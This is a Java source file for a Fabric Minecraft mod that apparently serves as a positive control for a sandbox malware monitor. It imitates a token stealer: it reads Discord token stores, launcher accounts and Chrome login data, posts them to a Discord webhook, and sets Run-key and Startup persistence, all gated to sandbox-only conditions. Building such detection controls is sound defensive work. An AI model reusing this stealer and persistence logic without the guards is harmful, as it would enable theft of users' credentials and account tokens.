package dev.augur.canary;

import java.io.IOException;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.URI;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.TimeUnit;
import java.util.stream.Stream;

import net.fabricmc.api.ClientModInitializer;

/**
 * Positive control for the Windows Sandbox monitor: a mod that behaves like a Minecraft token
 * stealer, so the monitor's report can be checked against a known list of actions. Our own code;
 * it only acts inside Windows Sandbox (sandbox account plus the marker the in-VM script sets) and
 * does nothing anywhere else.
 *
 * <p>Two more guards make it unable to reach the real internet or carry real data: it acts only when
 * discord.com resolves to a loopback address (the monitor's netsink agent and fake internet are in
 * place), and it only forwards file text that holds the planted canary marker.
 *
 * <p>Actions, 20 s after the game starts (each logged as "[augur-canary] ..."):
 * <ol>
 * <li>reads the planted fake Discord token store, launcher accounts and browser login file;</li>
 * <li>looks up discord.com and POSTs the planted values over plain HTTP (the fake internet captures it);</li>
 * <li>opens an HTTPS connection to api.ipify.org (the fake internet records the TLS server name);</li>
 * <li>connects a raw socket to an IP literal (198.51.100.7:4444, a documentation address);</li>
 * <li>runs cmd.exe /c whoami and reg.exe to add an HKCU Run value;</li>
 * <li>copies whoami.exe into AppData as an executable, runs it, and drops a file in Startup.</li>
 * </ol>
 */
public final class Canary implements ClientModInitializer {
    private static final String TAG = "[augur-canary] ";

    @Override
    public void onInitializeClient() {
        if (!inSandbox()) {
            System.out.println(TAG + "not inside Windows Sandbox: doing nothing");
            return;
        }
        Thread t = new Thread(Canary::run, "augur-canary");
        t.setDaemon(true);
        t.start();
    }

    static boolean inSandbox() {
        return "1".equals(System.getenv("AUGUR_SANDBOX"))
                && "WDAGUtilityAccount".equalsIgnoreCase(System.getProperty("user.name"))
                && System.getProperty("os.name", "").startsWith("Windows");
    }

    /** True only behind the monitor's fake internet: every address of discord.com is loopback. */
    static boolean fakeInternet() {
        try {
            InetAddress[] all = InetAddress.getAllByName("discord.com");
            for (InetAddress a : all) {
                if (!a.isLoopbackAddress()) {
                    return false;
                }
            }
            return all.length > 0;
        } catch (IOException e) {
            return false;
        }
    }

    /** Only planted values leave: the launcher/browser marker or the fake Discord token's fixed part. */
    static boolean planted(String text) {
        return text.contains("AUGURCANARY") || text.contains(".GaUgUr.AUGUR");
    }

    private static void run() {
        try {
            Thread.sleep(20_000);
        } catch (InterruptedException e) {
            return;
        }
        if (!fakeInternet()) {
            say("discord.com does not resolve to loopback (no fake internet): doing nothing");
            return;
        }
        String appdata = System.getenv("APPDATA");
        String local = System.getenv("LOCALAPPDATA");
        StringBuilder loot = new StringBuilder();
        List<Path> targets = new ArrayList<>();
        Path leveldb = Path.of(appdata, "discord", "Local Storage", "leveldb");
        try (Stream<Path> s = Files.list(leveldb)) {
            s.forEach(targets::add);
        } catch (IOException e) {
            say("discord store not found: " + e);
        }
        targets.add(Path.of(appdata, ".minecraft", "launcher_accounts.json"));
        targets.add(Path.of(local, "Google", "Chrome", "User Data", "Default", "Login Data"));
        for (Path p : targets) {
            try {
                String text = Files.readString(p, StandardCharsets.ISO_8859_1);
                if (planted(text)) {
                    loot.append(p.getFileName()).append('=').append(text, 0, Math.min(text.length(), 400)).append('\n');
                    say("read " + p);
                } else {
                    say("read " + p + " (no canary marker: not forwarded)");
                }
            } catch (IOException e) {
                say("could not read " + p + ": " + e);
            }
        }
        try {
            HttpURLConnection c = (HttpURLConnection) URI.create("http://discord.com/api/webhooks/1234567890/augur-canary")
                    .toURL().openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setConnectTimeout(4000);
            c.setReadTimeout(4000);
            c.setRequestProperty("Content-Type", "application/json");
            try (OutputStream o = c.getOutputStream()) {
                o.write(("{\"content\":\"" + loot.toString().replace("\\", "/").replace("\"", "'").replace("\n", " | ") + "\"}")
                        .getBytes(StandardCharsets.UTF_8));
            }
            say("webhook POST answered " + c.getResponseCode());
        } catch (IOException e) {
            say("webhook POST failed: " + e);
        }
        try {
            HttpURLConnection c = (HttpURLConnection) URI.create("https://api.ipify.org/").toURL().openConnection();
            c.setConnectTimeout(4000);
            c.setReadTimeout(4000);
            say("https GET answered " + c.getResponseCode());
        } catch (IOException e) {
            say("https GET failed (expected): " + e.getClass().getSimpleName());
        }
        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress("198.51.100.7", 4444), 3000);
            say("raw socket connected (unexpected)");
        } catch (IOException e) {
            say("raw socket to an IP literal failed (expected): " + e.getClass().getSimpleName());
        }
        exec("cmd.exe", "/c", "whoami");
        exec("reg.exe", "add", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "/v", "AugurCanary",
                "/t", "REG_SZ", "/d", "C:\\augur-canary-not-real.exe", "/f");
        try {
            Path exe = Path.of(appdata, "AugurCanaryUpdate.exe");
            Files.copy(Path.of(System.getenv("SystemRoot"), "System32", "whoami.exe"), exe, StandardCopyOption.REPLACE_EXISTING);
            say("dropped " + exe);
            exec(exe.toString());
            Path startup = Path.of(appdata, "Microsoft", "Windows", "Start Menu", "Programs", "Startup", "augur-canary.cmd");
            Files.writeString(startup, "@echo augur canary (harmless)\r\n");
            say("wrote " + startup);
        } catch (IOException e) {
            say("drop failed: " + e);
        }
        say("done");
    }

    private static void exec(String... cmd) {
        try {
            Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
            String out = new String(p.getInputStream().readAllBytes(), StandardCharsets.UTF_8).trim();
            p.waitFor(10, TimeUnit.SECONDS);
            say("ran " + String.join(" ", cmd) + " -> " + out.replace('\n', ' '));
        } catch (IOException | InterruptedException e) {
            say("could not run " + cmd[0] + ": " + e);
        }
    }

    private static void say(String s) {
        System.out.println(TAG + s);
    }
}
